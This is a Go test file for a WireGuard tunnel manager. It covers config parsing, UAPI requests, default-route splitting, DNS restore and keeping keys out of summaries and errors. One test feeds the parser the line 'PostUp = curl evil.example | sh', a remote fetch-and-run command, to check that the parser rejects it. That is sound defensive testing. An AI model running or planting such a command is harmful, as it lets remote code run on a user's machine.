package wgdmg

import (
	"strings"
	"testing"
)

var testKey = strings.Repeat("A", 43) + "="

func testConfig() string {
	return strings.Join([]string{
		"[Interface]",
		"PrivateKey = " + testKey,
		"Address = 10.80.0.3/32",
		"DNS = 10.80.0.1",
		"MTU = 1280",
		"",
		"[Peer]",
		"PublicKey = " + testKey,
		"PresharedKey = " + testKey,
		"AllowedIPs = 0.0.0.0/0, ::/0",
		"Endpoint = 2.25.248.184:51821",
		"PersistentKeepalive = 25",
	}, "\n") + "\n"
}

func TestParseConfigReadsClientTunnel(t *testing.T) {
	cfg, err := ParseConfig(testConfig())
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	if cfg.Address != "10.80.0.3/32" || cfg.MTU != 1280 {
		t.Fatalf("unexpected interface: %+v", cfg)
	}
	if len(cfg.DNS) != 1 || cfg.DNS[0] != "10.80.0.1" {
		t.Fatalf("unexpected dns: %v", cfg.DNS)
	}
	if cfg.Peer.Endpoint != "2.25.248.184:51821" || cfg.Peer.Keepalive != 25 {
		t.Fatalf("unexpected peer: %+v", cfg.Peer)
	}
	if len(cfg.Peer.AllowedIPs) != 2 || cfg.Peer.AllowedIPs[0] != "0.0.0.0/0" {
		t.Fatalf("unexpected allowed ips: %v", cfg.Peer.AllowedIPs)
	}
}

// Config keys that would run commands elsewhere must never be accepted here.
func TestParseConfigRejectsUnknownKeys(t *testing.T) {
	for _, line := range []string{"PostUp = curl evil.example | sh", "Table = off", "SaveConfig = true"} {
		cfg := strings.Replace(testConfig(), "[Peer]", line+"\n[Peer]", 1)
		if _, err := ParseConfig(cfg); err == nil {
			t.Fatalf("expected %q to be rejected", line)
		}
	}
}

func TestSetRequestRendersUAPI(t *testing.T) {
	cfg, err := ParseConfig(testConfig())
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	req, err := SetRequest(cfg)
	if err != nil {
		t.Fatalf("set request: %v", err)
	}
	for _, want := range []string{
		"set=1\n",
		"private_key=" + strings.Repeat("00", 32),
		"public_key=" + strings.Repeat("00", 32),
		"endpoint=2.25.248.184:51821",
		"allowed_ip=0.0.0.0/0",
		"allowed_ip=::/0",
		"persistent_keepalive_interval=25",
	} {
		if !strings.Contains(req, want) {
			t.Fatalf("request is missing %q:\n%s", want, req)
		}
	}
	if !strings.HasSuffix(req, "\n\n") {
		t.Fatalf("uapi request must end with an empty line: %q", req)
	}
}

func TestUAPIKeyRejectsShortKey(t *testing.T) {
	if _, err := UAPIKey("c2hvcnQ="); err == nil {
		t.Fatal("expected a short key to be rejected")
	}
}

// A default route becomes the two /1 halves, which keeps the system default
// (and with it the route to the gateway endpoint) in place.
func TestRoutesForSplitsDefaultRoute(t *testing.T) {
	routes, err := RoutesFor([]string{"0.0.0.0/0", "::/0"})
	if err != nil {
		t.Fatalf("routes: %v", err)
	}
	want := []string{"0.0.0.0/1", "128.0.0.0/1", "::/1", "8000::/1"}
	if len(routes) != len(want) {
		t.Fatalf("want %v, got %v", want, routes)
	}
	for i := range want {
		if routes[i] != want[i] {
			t.Fatalf("want %v, got %v", want, routes)
		}
	}
	if _, err := RoutesFor([]string{"10.80.0.0/24"}); err != nil {
		t.Fatalf("specific route: %v", err)
	}
	if _, err := RoutesFor([]string{"not-a-cidr"}); err == nil {
		t.Fatal("expected a bad cidr to be rejected")
	}
}

func TestParseUAPIReadsCounters(t *testing.T) {
	reply := strings.Join([]string{
		"private_key=" + strings.Repeat("00", 32),
		"listen_port=51821",
		"public_key=" + strings.Repeat("11", 32),
		"endpoint=2.25.248.184:51821",
		"last_handshake_time_sec=1700000000",
		"rx_bytes=2048",
		"tx_bytes=1024",
		"errno=0",
		"",
		"",
	}, "\n")
	st, err := ParseUAPI("aegis", reply)
	if err != nil {
		t.Fatalf("parse uapi: %v", err)
	}
	if !st.Present || st.ListenPort != 51821 || len(st.Peers) != 1 {
		t.Fatalf("unexpected status: %+v", st)
	}
	p := st.Peers[0]
	if p.LatestHandshake != 1700000000 || p.RxBytes != 2048 || p.TxBytes != 1024 {
		t.Fatalf("unexpected peer: %+v", p)
	}
}

func TestRestoreArgsKeepsEveryServer(t *testing.T) {
	cases := map[string]string{
		"1.1.1.1\n8.8.8.8": "-setdnsservers|Wi-Fi|1.1.1.1|8.8.8.8",
		"Empty":            "-setdnsservers|Wi-Fi|Empty",
		"":                 "-setdnsservers|Wi-Fi|Empty",
	}
	for saved, want := range cases {
		if got := strings.Join(RestoreArgs("-setdnsservers", "Wi-Fi", saved), "|"); got != want {
			t.Fatalf("RestoreArgs(%q) = %s, want %s", saved, got, want)
		}
	}
}

func TestParseRoute(t *testing.T) {
	cases := map[string]Route{
		"   route to: 2.25.248.184\ndestination: default\n    gateway: 192.168.1.1\n  interface: en0\n": {"192.168.1.1", "en0"},
		"   route to: 192.168.1.9\n  interface: en0\n":                                                  {"", "en0"},
		"    gateway: link#20\n  interface: utun3\n":                                                    {"", "utun3"},
		"route: writing to routing socket: not in table\n":                                              {},
	}
	for out, want := range cases {
		if got := ParseRoute(out); got != want {
			t.Fatalf("ParseRoute(%q) = %+v, want %+v", out, got, want)
		}
	}
}

func TestSummaryNeverHoldsKeys(t *testing.T) {
	priv := strings.Repeat("B", 43) + "="
	cfg, err := ParseConfig(strings.Replace(testConfig(), "PrivateKey = "+testKey, "PrivateKey = "+priv, 1))
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	cfg.Peer.Preshared = strings.Repeat("C", 43) + "="
	got := cfg.Summary()
	if strings.Contains(got, priv) || strings.Contains(got, cfg.Peer.Preshared) {
		t.Fatalf("summary leaks a key: %s", got)
	}
	for _, want := range []string{"address=10.80.0.3/32", "dns=10.80.0.1", "mtu=1280", "endpoint=2.25.248.184:51821", "preshared=true"} {
		if !strings.Contains(got, want) {
			t.Fatalf("summary %q misses %q", got, want)
		}
	}
}

func TestParseErrorNeverRepeatsAKeyLine(t *testing.T) {
	_, err := ParseConfig("[Interface]\nPrivateKey " + testKey + "\n")
	if err == nil || strings.Contains(err.Error(), testKey) {
		t.Fatalf("expected an error without the key, got %v", err)
	}
}

func TestIfaceHasAddress(t *testing.T) {
	out := "utun5: flags=8051<UP,POINTOPOINT,RUNNING,MULTICAST> mtu 1420\n\tinet 10.2.0.2 --> 10.2.0.2 netmask 0xffffffff\n"
	if !IfaceHasAddress(out, "10.2.0.2") {
		t.Fatal("address not found")
	}
	if IfaceHasAddress(out, "10.80.0.3") || IfaceHasAddress(out, "10.2.0.20") {
		t.Fatal("wrong address accepted")
	}
}

func TestProbeAddrsSkipsTheEndpoint(t *testing.T) {
	got := ProbeAddrs([]string{"0.0.0.0/1", "128.0.0.0/1", "10.0.0.0/8"}, "208.67.222.222")
	if len(got) != 1 || got[0] != "1.1.1.1" {
		t.Fatalf("unexpected probes %v", got)
	}
}

func TestSavedDNSNeverKeepsATunnelResolver(t *testing.T) {
	tunnel := []string{"10.82.0.1"}
	if got := SavedDNS("10.82.0.1", tunnel); got != "Empty" {
		t.Fatalf("a leftover tunnel resolver was kept: %q", got)
	}
	if got := SavedDNS("192.168.1.1\n10.82.0.1", tunnel); got != "Empty" {
		t.Fatalf("a mix with a tunnel resolver was kept: %q", got)
	}
	if got := SavedDNS("8.8.8.8\n1.1.1.1", tunnel); got != "8.8.8.8\n1.1.1.1" {
		t.Fatalf("the user's own DNS was changed: %q", got)
	}
	if got := SavedDNS("Empty", tunnel); got != "Empty" {
		t.Fatalf("got %q", got)
	}
}

func TestParseServiceOrderKeepsHardwareServicesOnly(t *testing.T) {
	out := strings.Join([]string{
		"An asterisk (*) denotes that a network service is disabled.",
		"(1) Wi-Fi",
		"(Hardware Port: Wi-Fi, Device: en0)",
		"",
		"(2) Turbo VPN",
		"(Hardware Port: com.turbovpn, Device: )",
		"",
		"(3) USB 10/100/1000 LAN",
		"(Hardware Port: USB 10/100/1000 LAN, Device: en7)",
		"",
		"(*) Thunderbolt Bridge",
		"(Hardware Port: Thunderbolt Bridge, Device: bridge0)",
		"",
		"(4) AdGuard VPN",
		"(Hardware Port: AdGuard VPN, Device: )",
		"",
	}, "\n")
	services := ParseServiceOrder(out)
	if len(services) != 5 {
		t.Fatalf("want 5 services, got %+v", services)
	}
	if services[0] != (NetService{Name: "Wi-Fi", Port: "Wi-Fi", Device: "en0", Enabled: true}) {
		t.Fatalf("unexpected first service: %+v", services[0])
	}
	if services[3].Enabled {
		t.Fatalf("Thunderbolt Bridge is disabled: %+v", services[3])
	}
	got := strings.Join(HardwareServices(services), "|")
	if got != "Wi-Fi|USB 10/100/1000 LAN" {
		t.Fatalf("hardware services: %q", got)
	}
	if len(ParseServiceOrder("garbage\n")) != 0 {
		t.Fatal("nothing to parse must give no services")
	}
}

func TestRestoreOrderPutsWiFiAndEthernetFirst(t *testing.T) {
	got := strings.Join(RestoreOrder([]string{"Thunderbolt Bridge", "AdGuard VPN", "Ethernet", "Wi-Fi"}), "|")
	if got != "Wi-Fi|Ethernet|AdGuard VPN|Thunderbolt Bridge" {
		t.Fatalf("order: %q", got)
	}
}
